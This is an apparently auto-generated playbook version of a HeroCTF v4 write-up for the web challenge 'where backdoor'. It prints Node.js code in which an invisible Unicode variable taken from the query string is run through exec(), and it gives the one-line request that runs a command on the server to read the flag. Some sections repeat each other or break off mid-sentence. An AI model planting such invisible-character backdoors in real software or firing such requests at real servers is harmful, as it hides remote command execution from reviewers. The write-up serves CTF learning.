# where backdoor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C8711183BC604D0`
> Repository: HeroCTF/HeroCTF_v4
> Original path: Web/whereBackdoor/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/Web/whereBackdoor/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** HeroCTF V 4
**Difficulty:** 

## Description

These web masters are trying to show off their skills. But in reality, there are kind of lazy. They left a backdoor on the server for them to do some maintenance. Find it, exploit it :) Format : <REDACTED_FLAG> Author : Log_s

## Concept

These web masters are trying to show off their skills. But in reality, there are kind of lazy. They left a backdoor on the server for them to do some maintenance. Find it, exploit it :) Format : <REDACTED_FLAG> Author : Log_s

## Objective

Reproduce the documented solution for where backdoor and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up
- Write up (command 2)

## Tools

file

## Phases

### analysis: Write up

First things first after looking around the website, we indentify the intersting part that allows us to interact with the backend, through a very simple API. It's probably the part we'll need to leverage to gain access to the machine. Fortunatly, we have access to the source code (at the bottom of the page there is a link to an archive). The intersting part is the server_health endpoint, described in server/server.js. The only way to achieve code execution is through the exec() function, which i

```javascript
app.get('/server_health', cors(corsOptions), async (req, res) => {
    var { timeout,ㅤ} = req.query;
    const checkCommands = [
        '/bin/bash /home/player/scripts/fileIntegrity.sh',
        '/bin/bash /home/player/scripts/isUp.sh localhost:80',
        '/bin/bash /home/player/scripts/isUp.sh localhost:3000',ㅤ
    ];

    var t = 0;
    if (timeout != "") {
        t = parseInt(t);
    }

    try {
        output = ""
        await Promise.all(checkCommands.map(async (cmd) => {
            try {
                r = await exec(cmd, { timeout: t });
                output += r.stdout.trim() || r.stderr.trim();
            } catch (err) {
                output += "";
            }
            output += "\n"
        }));
        res.status(200);
        res.send(output.trim());
    } catch(e) {
        res.status(500);
        res.send('Server status : ERROR');
    }
});
```

**Expected:** ㅤ

### analysis: Write up (command 2)

First things first after looking around the website, we indentify the intersting part that allows us to interact with the backend, through a very simple API. It's probably the part we'll need to leverage to gain access to the machine. Fortunatly, we have access to the source code (at the bottom of the page there is a link to an archive). The intersting part is the server_health endpoint, described in server/server.js. The only way to achieve code execution is through the exec() function, which i

```bash
/server_health?%E3%85%A4=cat%20../flag.txt

File integrity : OK
<REDACTED_FLAG>
localhost:80: UP
localhost:3000: UP
```

**Expected:** ㅤ

## Source

- Repository: `HeroCTF/HeroCTF_v4`
- Path: `Web/whereBackdoor/README.md`
- Commit: `33057ed37e9c119c4ac9f949c9c14c451e46af4c`
- URL: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/Web/whereBackdoor/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
